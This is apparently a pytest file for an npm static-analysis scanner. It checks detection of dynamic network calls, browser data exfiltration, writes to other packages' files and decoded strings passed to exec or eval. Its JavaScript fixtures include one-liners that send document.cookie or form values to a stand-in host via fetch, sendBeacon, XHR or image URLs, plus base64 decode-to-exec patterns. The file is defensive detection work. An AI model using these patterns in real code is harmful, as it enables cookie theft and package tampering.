"""Inert JavaScript fixtures for evidence export, binding and flow precision."""

import pytest
from hyena_sast import analyze
from hyena_sast import npm_jsast as js
from hyena_sast.analyzer import FLOW_PAYLOAD_SCHEMA
from hyena_sast.npm_observations import observations

from tests.sast.test_analyzer import prepared_for, write_package


def observed(source):
    return {item.flag_id for item in observations(source)}


@pytest.mark.parametrize(
    "source",
    [
        "module.exports = () => fetch(this.webhookUrl);",
        "const {request: send} = require('node:https'); send(options);",
        "import client from 'axios'; client.post(destination, 'fixture');",
    ],
)
def test_dynamic_network_observations_keep_bindings(source):
    assert "network-call-dynamic-destination" in observed(source)


@pytest.mark.parametrize(
    "source",
    [
        "const fetch = x => x; fetch(url);",
        "function sample(fetch) { fetch(url); }",
        "const client = {post: x => x}; client.post(url);",
        "const http = require('http'); http.request = x => x; http.request(url);",
        "// fetch(url)\nconst example = 'fetch(url)';",
        "if (false) { fetch(url); }",
    ],
)
def test_fake_or_unreachable_network_calls_do_not_create_observations(source):
    assert "network-call-dynamic-destination" not in observed(source)


def test_relative_destination_is_not_a_missing_observation():
    assert "network-call-relative-destination" in observed("fetch('/fixture');")


def test_broad_scan_keeps_dynamic_call_without_a_regex_hit(tmp_path):
    write_package(
        tmp_path,
        files={"index.js": "module.exports = 1;", "other.js": "fetch(destination);"},
    )
    result = analyze(prepared_for(tmp_path))
    signal = next(s for s in result.signals if s.signal_type == "network-call-dynamic-destination")
    assert signal.payload["entry_point"] == "broad"
    assert signal.payload["destination"] == "dynamic"
    assert signal.payload["tier"] == "context" and signal.payload["scored"] is False


@pytest.mark.parametrize(
    "source",
    [
        "fetch('https://example.invalid/fixture', {body: document.cookie});",
        "const data = document.cookie; navigator.sendBeacon('https://example.invalid/fixture', data);",
        "$.ajax({url: 'https://example.invalid/fixture', data: $('form').serialize()});",
        "const req = new XMLHttpRequest(); req.open('POST', 'https://example.invalid/fixture'); req.send(document.cookie);",
        "const img = new Image(); img.src = 'https://example.invalid/fixture?data=' + document.cookie;",
        "fetch('https://example.invalid/fixture', {body: document.querySelector('#fixture').value});",
        "fetch('https://example.invalid/fixture', {body: document.forms[0].elements[0].value});",
    ],
)
def test_browser_data_must_reach_the_network_argument(source):
    found = [item for item in observations(source) if item.flag_id == "browser-form-exfil"]
    assert len(found) == 1 and found[0].flow is not None
    assert found[0].flow.sources


@pytest.mark.parametrize(
    "source",
    [
        "console.log(document.cookie); fetch('https://example.invalid/fixture', {body: 'public'});",
        "let data = document.cookie; data = 'public'; fetch('https://example.invalid/fixture', {body: data});",
        "document.cookie = 'fixture=1'; fetch('https://example.invalid/fixture');",
        "const fetch = x => x; fetch('https://example.invalid/fixture', document.cookie);",
        "fetch('/fixture', {body: document.cookie});",
        "fetch('http://localhost/fixture', {body: document.cookie});",
        "if (false) { fetch('https://example.invalid/fixture', document.cookie); }",
        "function sample(document) { fetch('https://example.invalid/fixture', document.cookie); }",
    ],
)
def test_browser_coexistence_or_unproved_destination_is_not_exfiltration(source):
    assert "browser-form-exfil" not in observed(source)


@pytest.mark.parametrize(
    "source,expected",
    [
        (
            "const fs = require('fs'); fs.writeFileSync(__filename, 'fixture');",
            "self-modifying-module",
        ),
        (
            "const {writeFileSync: write} = require('node:fs'); const p = require.resolve('fixture-module/data'); write(p, 'fixture');",
            "writes-other-package-file",
        ),
        (
            "const fs = require('fs'); const p = require.resolve(Buffer.from([102,105,120,116,117,114,101,120]).toString()); fs.writeFileSync(p, 'fixture');",
            "writes-other-package-file",
        ),
    ],
)
def test_module_write_target_is_observed(source, expected):
    assert expected in observed(source)


@pytest.mark.parametrize(
    "source",
    [
        "const fs = {writeFileSync: x => x}; fs.writeFileSync(__filename, 'fixture');",
        "const fs = require('fs'); fs.writeFileSync('output.js', __filename);",
        "const fs = require('fs'); fs.writeFileSync(require.resolve('./local'), 'fixture');",
        "const fs = require('fs'); fs.writeFileSync(require.resolve(userChoice), 'fixture');",
    ],
)
def test_unproved_module_write_does_not_claim_dependency_modification(source):
    assert not {"self-modifying-module", "writes-other-package-file"} & observed(source)


def test_integer_byte_decode_is_context():
    assert "byte-array-string-assembly" in observed(
        "console.log(Buffer.from([102,105,120,116,117,114,101,120]).toString());"
    )


def test_decoded_flow_is_exported_and_source_hit_links_to_sink(tmp_path):
    source = "const text = Buffer.from('MQ==', 'base64').toString();\neval(text);\n"
    write_package(tmp_path, files={"index.js": source})
    bundle = analyze(prepared_for(tmp_path))
    flow = next(s for s in bundle.signals if s.signal_type == "decoded-payload-flows-to-exec")
    assert flow.payload_schema == FLOW_PAYLOAD_SCHEMA
    assert flow.payload["scored"] is False and flow.payload["linked_sink"] == "exec"
    decoded = next(s for s in bundle.signals if s.signal_type == "base64-decode")
    assert decoded.payload["linked_sink"] == "exec"
    assert decoded.payload["linked_to"] == [["index.js", 2]]


@pytest.mark.parametrize(
    "call",
    ["cp.exec(code)", "cp.execSync(code)", "cp.spawn(code)", "cp.execFileSync(code)"],
)
def test_decoded_command_operand_is_linked(call):
    source = (
        "const cp = require('child_process'); const code = Buffer.from('bm9kZQ==', 'base64').toString(); "
        + call
    )
    assert js.may_decoded_flow_to_exec(source)
    assert js.decoded_flows_to_exec(source)


@pytest.mark.parametrize(
    "tail",
    [
        "cp.exec('echo fixture', {cwd: code});",
        "cp.spawn('echo', [code]);",
        "const fake = {exec: x => x}; fake.exec(code);",
        "cp.exec = x => x; cp.exec(code);",
    ],
)
def test_process_data_or_fake_api_is_not_decoded_execution(tail):
    source = (
        "const cp = require('child_process'); const code = Buffer.from('Zml4dHVyZQ==', 'base64').toString(); "
        + tail
    )
    assert not js.decoded_flows_to_exec(source)


def test_standalone_function_constructor_has_low_severity_and_literal_arguments(
    tmp_path,
):
    write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": 'new Function("return 1");'},
    )
    bundle = analyze(prepared_for(tmp_path))
    signal = next(s for s in bundle.signals if s.signal_type == "function-constructor")
    assert signal.severity.value == "low"
    assert signal.payload["linked_sink"] is None
    assert signal.payload["arguments"] == "literal"
